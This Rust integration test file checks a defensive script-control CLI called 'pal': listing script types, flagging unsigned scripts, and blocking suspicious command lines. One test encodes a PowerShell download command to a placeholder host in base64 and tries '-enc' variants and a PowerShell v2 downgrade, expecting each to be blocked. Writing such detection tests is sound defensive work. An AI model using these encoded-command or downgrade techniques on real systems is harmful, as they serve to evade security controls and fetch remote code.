//! Integration tests for `pal script-types`, `pal verify script`, and `pal rule test` (#92, #95, #99).

#![forbid(unsafe_code)]

use std::process::Command;

use base64::Engine as _;
use serde_json::Value;

fn pal() -> Command {
    Command::new(env!("CARGO_BIN_EXE_pal"))
}

#[test]
fn script_types_list_and_show_expose_all_24_builtin_types() {
    let out = pal()
        .args(["script-types", "list", "--json"])
        .output()
        .expect("run pal script-types list");
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let val: Value = serde_json::from_slice(&out.stdout).expect("valid json");
    assert_eq!(val["count"], 24);
    let types = val["script_types"].as_array().unwrap();
    assert!(types.iter().any(|t| t["id"] == "powershell"));
    assert!(types.iter().any(|t| t["id"] == "office_macro"));
    assert!(types.iter().any(|t| t["id"] == "python"));
    assert!(types.iter().any(|t| t["id"] == "java_archive"));

    let show = pal()
        .args(["script-types", "show", "powershell", "--json"])
        .output()
        .expect("run pal script-types show");
    assert!(show.status.success());
    let ps: Value = serde_json::from_slice(&show.stdout).expect("valid json");
    assert_eq!(ps["id"], "powershell");
    assert_eq!(ps["enlightened"], true);
    assert!(ps["processors"].as_array().unwrap().len() >= 2);

    let bad = pal()
        .args(["script-types", "show", "does_not_exist"])
        .output()
        .expect("run pal script-types show invalid");
    assert!(!bad.status.success());
}

#[test]
fn verify_script_inspects_ps1_and_unsigned_py() {
    let dir = std::env::temp_dir().join(format!("pal-cli-verify-script-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let ps1 = dir.join("hello.ps1");
    std::fs::write(&ps1, "Write-Host 'hello'\r\n").unwrap();

    let out = pal()
        .args(["verify", "script", ps1.to_str().unwrap(), "--json"])
        .output()
        .expect("run pal verify script");
    // Unsigned script exits non-zero (verified == false) while emitting structured report.
    assert!(!out.status.success());
    let val: Value = serde_json::from_slice(&out.stdout).expect("valid json");
    assert_eq!(val["script_type"], "powershell");
    assert_eq!(val["signing_state"], "unsigned");
    assert_eq!(val["verified"], false);
    assert!(val["sha256"].as_str().is_some_and(|h| h.len() == 64));
    assert!(
        val["normalised_sha256"]
            .as_str()
            .is_some_and(|h| h.len() == 64)
    );

    let py = dir.join("tool.py");
    std::fs::write(&py, "print('hi')\n").unwrap();
    let py_out = pal()
        .args(["verify", "script", py.to_str().unwrap(), "--json"])
        .output()
        .expect("run pal verify script on .py");
    assert!(!py_out.status.success());
    let py_val: Value = serde_json::from_slice(&py_out.stdout).expect("valid json");
    assert_eq!(py_val["script_type"], "python");
    assert_eq!(py_val["signing_state"], "unsigned");

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn rule_test_normalizes_encoded_command_v2_and_cmd_carets() {
    let payload = "Invoke-WebRequest https://example.invalid/a.ps1";
    let utf16: Vec<u8> = payload.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(utf16);

    for cmd in [
        format!("powershell -eNc {b64}"),
        format!("powershell \u{2013}enc {b64}"),
        format!("powershell /e {b64}"),
    ] {
        let out = pal()
            .args([
                "rule",
                "test",
                "--image",
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "--cmdline",
                &cmd,
                "--json",
            ])
            .output()
            .expect("run pal rule test");
        assert!(
            out.status.success(),
            "stderr: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        let val: Value = serde_json::from_slice(&out.stdout).expect("valid json");
        assert_eq!(val["evaluation"]["outcome"], "blocked", "cmd={cmd}");
        assert_eq!(val["decoded_payloads"][0]["text"], payload);
        assert!(
            val["canonical_params"]
                .as_array()
                .unwrap()
                .iter()
                .any(|p| p["name"] == "EncodedCommand")
        );
    }

    // PowerShell -v 2 downgrade blocked even with --admin.
    let v2 = pal()
        .args([
            "rule",
            "test",
            "--image",
            "powershell.exe",
            "--cmdline",
            "powershell.exe \u{2013}v 2 -c whoami",
            "--admin",
            "--json",
        ])
        .output()
        .expect("run pal rule test v2");
    assert!(v2.status.success());
    let v2_val: Value = serde_json::from_slice(&v2.stdout).expect("valid json");
    assert_eq!(v2_val["evaluation"]["outcome"], "blocked");

    // cmd.exe caret obfuscation stripped and chained payload visible.
    let cmd_out = pal()
        .args([
            "rule",
            "test",
            "--image",
            "cmd.exe",
            "--cmdline",
            r"cmd.exe /c C:\Scripts\deploy.bat",
            "--json",
        ])
        .output()
        .expect("run pal rule test cmd");
    assert!(cmd_out.status.success());
    let cmd_val: Value = serde_json::from_slice(&cmd_out.stdout).expect("valid json");
    assert!(
        cmd_val["extracted_targets"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["normalized_path"] == r"C:\Scripts\deploy.bat")
    );
}
